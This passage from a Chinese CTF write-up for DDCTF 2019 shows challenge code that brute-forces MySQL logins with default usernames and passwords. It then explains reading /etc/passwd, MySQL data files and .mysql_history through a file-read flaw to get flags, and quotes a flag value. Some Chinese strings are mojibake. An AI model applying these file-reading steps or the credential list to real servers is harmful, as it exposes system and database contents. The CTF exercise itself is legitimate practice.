        return jsonify({"code": 404, "msg": "å¿
é¡»è¾å
¥ip", "data": []})
    if is_inner_ipaddress(target_ip):
        return jsonify({"code": 404, "msg": "ipä¸è½æ¯å
ç½ip", "data": []})
    tmp_agent_result = get_agent_result(target_ip, agent_port)
    if not tmp_agent_result[0] == 1:
	tem_result = tmp_agent_result[1]
        result.append(base64.b64encode(tem_result))
        return jsonify({"code": 404, "msg": "æå¡å¨æªå¼å¯mysql", "data": result})

    tmp_result =mysql_scan(target_ip, target_port)

    if not tmp_result['Flag'] == 1:
        tem_result = tmp_agent_result[1]
        result.append(base64.b64encode(tem_result))
        return jsonify({"code": 0, "msg": "æªæ«æåºå¼±å£ä»¤", "data": []})
    else:
        tem_result = tmp_agent_result[1]
        result.append(base64.b64encode(tem_result))
        result.append(tmp_result)
        return jsonify({"code": 0, "msg": "æå¡å¨å­å¨å¼±å£ä»¤", "data": result})

def checkip(ip):
    p = re.compile('^((25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(25[0-5]|2[0-4]\d|[01]?\d\d?)$')
    if p.match(ip):
        return True
    else:
        return False

def curl(url):
    tmp = Popen(['curl', url, '-L', '-o', 'content.log'], stdout=PIPE)
    tmp.wait()
    result = tmp.stdout.readlines()
    return result

def get_agent_result(ip, port):

    str_port = str(port)
    url = 'http://'+ip + ':' + str_port
    curl(url)
    if not os.path.exists('content.log'):
        return (0, 'æªå¼å¯agent')
    with open('content.log') as f1:
        tmp_list = f1.readlines()
        response = ''.join(tmp_list)
    os.remove('content.log')
    if not 'mysqld' in response:
        return (0, response)
    else:
        return (1, response)

def ip2long(ip_addr):

    return unpack("!L", inet_aton(ip_addr))[0]

def is_inner_ipaddress(ip):

    ip = ip2long(ip)
    return ip2long('127.0.0.0') >> 24 == ip >> 24 or \
            ip2long('10.0.0.0') >> 24 == ip >> 24 or \
            ip2long('172.16.0.0') >> 20 == ip >> 20 or \
            ip2long('192.168.0.0') >> 16 == ip >> 16

def mysql_scan(ip, port):

    port = int(port)
    weak_user = ['root', 'admin', 'mysql']
    weak_pass = ['', 'mysql', 'root', 'admin', 'test']
    Flag = 0
    for user in weak_user:
        for pass_wd in weak_pass:
            if mysql_login(ip,port, user, pass_wd):
                Flag = 1
                tmp_dic = {'weak_user': user, 'weak_passwd': pass_wd, 'Flag': Flag}
                return tmp_dic
            else:
                tmp_dic = {'weak_user': '', 'weak_passwd': '', 'Flag': Flag}
                return tmp_dic

def mysql_login(host, port, username, password):
    '''mysql login check'''

    try:
        conn = MySQLdb.connect(
            host=host,
            user=username,
            passwd=password,
            port=port,
            connect_timeout=1,
            )
        print ("[H:%s P:%s U:%s P:%s]Mysql login Success" % (host,port,username,password),"Info")
        conn.close()
        return True
    except MySQLdb.Error, e:

        print ("[H:%s P:%s U:%s P:%s]Mysql Error %d:" % (host,port,username,password,e.args[0]),"Error")
        return False
```

可以读`/etc/passwd`拿到 mysql 的路径，然后根据 mysql 的路径与 flag 在数据库中的位置提示，我们可以直接读`/var/lib/mysql/security/flag.ibd`中可以拿到 flag，也可以读`/var/lib/mysql/ibdata1`，只是这个文件一般比较大。

![](https://blogpic.zdy.world/img/20190610004554.jpg)

也有师傅说可以读`.mysqlhistory`

![](https://blogpic.zdy.world/img/20190610005095.jpg)

`.mysql_history`虽然读不到数据库内容，但是在这里可以看到这里出题者是用了`insert`，我们可以看到他的操作的语句，也拿到了 flag

这里可以读到吃鸡那题的代码，路径为`/home/dc2-user/ctf_web_1/web_1/main/views.py`

```
from flask import jsonify, request,redirect
from app import mongodb
from app.unitis.tools import get_md5, num64_to_32
from app.main.db_tools import get_balance, creat_env_db, search_bill, secrity_key, get_bill_id
import uuid
from urllib import unquote

mydb = mongodb.db

flag = '''DDCTF{chiken_dinner_hyMCX[n47Fx)}'''
```

## Web 8 WEB 再来1杯Java

### Description

{% colorquote info %}

绑定Host访问：

116.85.48.104 c1n0h7ku1yw24husxkxxgn3pcbqu56zj.ddctf2019.com

<http://c1n0h7ku1yw24husxkxxgn3pcbqu56zj.ddctf2019.com:5023/>

{% endcolorquote %}

### Hacking

比赛的时候搞不出来…赛后复现看起来得搞挺多的…还是另开一篇写吧。
